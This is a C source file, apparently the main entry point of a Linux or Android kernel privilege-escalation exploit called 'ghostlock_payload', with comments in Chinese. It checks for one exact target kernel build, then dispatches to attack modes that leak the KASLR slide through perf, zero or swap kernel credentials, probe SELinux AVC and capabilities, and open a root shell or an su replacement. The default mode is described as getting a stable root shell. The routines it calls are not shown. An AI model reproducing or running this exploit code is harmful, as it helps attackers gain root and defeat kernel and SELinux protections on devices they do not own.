/* SPDX-License-Identifier: AGPL-3.0-only */
/* entry.c (slim) — 仅保留最终可用路径
 * 用法：
 *   ghostlock_payload rootloop  [logdir]   # 获取稳定 root shell（默认）
 *   ghostlock_payload leak      [logdir]   # Gate 6b 只读泄漏校验
 *   ghostlock_payload retain    [logdir]   # Gate 7 保持性验证（hostname）
 *   ghostlock_payload perfslide [logdir]   # 仅检查 perf KASLR slide 是否可用
 */
#include "common.h"
#include <sys/utsname.h>
#include <stdarg.h>

static int g_log_fd = -1;

int y75_perf_slide(uint64_t *out_slide); /* src/ro_slide.c */

void disklog_write(const char *fmt, ...) {
  if (g_log_fd < 0) return;
  char buf[2048];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(buf, sizeof(buf) - 1, fmt, ap);
  va_end(ap);
  if (n < 0) return;
  if (n > (int)sizeof(buf) - 2) n = (int)sizeof(buf) - 2;
  buf[n++] = '\n';
  ssize_t w = write(g_log_fd, buf, (size_t)n);
  (void)w;
  fsync(g_log_fd);
}

static void log_open(const char *dir) {
  if (!dir || !dir[0]) return;
  char path[512];
  snprintf(path, sizeof(path), "%s/payload.log", dir);
  g_log_fd = open(path, O_WRONLY | O_CREAT | O_APPEND | O_SYNC | O_CLOEXEC, 0644);
}

static int guard_kernel(int quiet) {
  struct utsname u;
  if (uname(&u) != 0) { pr_error("guard: uname failed errno=%d\n", errno); return 0; }
  if (!quiet) pr_info("guard: uname %s %s %s\n", u.sysname, u.release, u.version);
  if (strcmp(u.release, GUARD_KERNEL_RELEASE) != 0) {
    pr_error("guard: release mismatch want=%s got=%s\n", GUARD_KERNEL_RELEASE, u.release);
    return 0;
  }
  if (!strstr(u.version, GUARD_BUILD_SUBSTR)) {
    pr_error("guard: build string mismatch\n");
    return 0;
  }
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) { pr_error("guard: boot_id unreadable errno=%d\n", errno); return 0; }
  close(fd);
  if (!quiet) pr_success("guard: ok\n");
  return 1;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);
  set_unbuffer();
  const char *mode = (argc > 1) ? argv[1] : "rootloop";
  int arg_off = 2;
  const char *base = strrchr(argv[0], '/');
  base = base ? base + 1 : argv[0];
  if (strcmp(base, "su") == 0 || strcmp(base, "rootsu") == 0) { mode = "su"; arg_off = 1; }
  int quiet = (strcmp(mode, "su") == 0);   /* clean stdout for su -c */
  if (argc > 2 && !quiet) log_open(argv[2]);
  if (!quiet) {
    log_startup_context();
    pr_success("payload start pid=%d uid=%d mode=%s\n", getpid(), getuid(), mode);
  }
  if (!guard_kernel(quiet)) { pr_error("guard failed; refusing to run\n"); return 2; }
  if (strcmp(mode, "ro") == 0) {
    uint64_t sl = 0;
    int r = y75_perf_slide(&sl);
    pr_success("ro: slide ret=%d slide=%016llx text=%016llx\n", r,
               (unsigned long long)sl,
               (unsigned long long)(KIMAGE_TEXT_BASE + sl));
    return r == 0 ? 0 : 1;
  }
  if (strcmp(mode, "leak") == 0) return gate6b_leak_run();
  if (strcmp(mode, "pdump") == 0) return pdump_run();
  if (strcmp(mode, "wprobe") == 0) return wprobe_run();
  if (strcmp(mode, "retain") == 0) return gate7_retention_run();
  if (strcmp(mode, "rootloop") == 0) return rootloop_run();
  if (strcmp(mode, "direct") == 0) return direct_escalation_run();
  if (strcmp(mode, "regprobe") == 0) return y75_perf_reg_probe();
  if (strcmp(mode, "taskprobe") == 0) return y75_perf_task_probe();
  if (strcmp(mode, "credprobe") == 0) return y75_perf_cred_probe();
  if (strcmp(mode, "pdprobe") == 0) return y75_perf_pdb_probe();
  if (strcmp(mode, "typeprobe") == 0) return y75_perf_type_probe();
  if (strcmp(mode, "avcleak") == 0) return y75_perf_avc_probe();
  if (strcmp(mode, "permmap") == 0) return permmap_run();
  if (strcmp(mode, "permfull") == 0) return permfull_run();
  if (strcmp(mode, "capmount") == 0) return capmount_run();
  if (strcmp(mode, "capbset") == 0) return capbset_run();
  if (strcmp(mode, "capd") == 0) return capd_run();
  if (strcmp(mode, "capc") == 0) return capc_run();
  if (strcmp(mode, "nodie") == 0) return nodie_run();
  if (strcmp(mode, "bread") == 0) return bread_run();
  if (strcmp(mode, "rootshell") == 0) return rootshell_run(argc - 2, argv + 2);
  if (strcmp(mode, "su") == 0) return su_run(argc - arg_off, argv + arg_off);
  if (strcmp(mode, "capget1") == 0) return capget1_run();
  if (strcmp(mode, "caprt") == 0) return caprt_run();
  if (strcmp(mode, "capget2") == 0) return capget2_run();
  if (strcmp(mode, "avc1") == 0) return avc1_run();
  if (strcmp(mode, "credzero") == 0) return credzero_run();
  if (strcmp(mode, "credswap") == 0) return credswap_run();
  if (strcmp(mode, "perfslide") == 0) {
    uint64_t s = 0;
    int r = y75_perf_slide(&s);
    pr_success("perfslide: ret=%d slide=%016llx\n", r,
               (unsigned long long)s);
    return r == 0 ? 0 : 1;
  }
  pr_error("usage: %s [rootloop|direct|leak|retain|perfslide|ro] [logdir]\n", argv[0]);
  return 2;
}
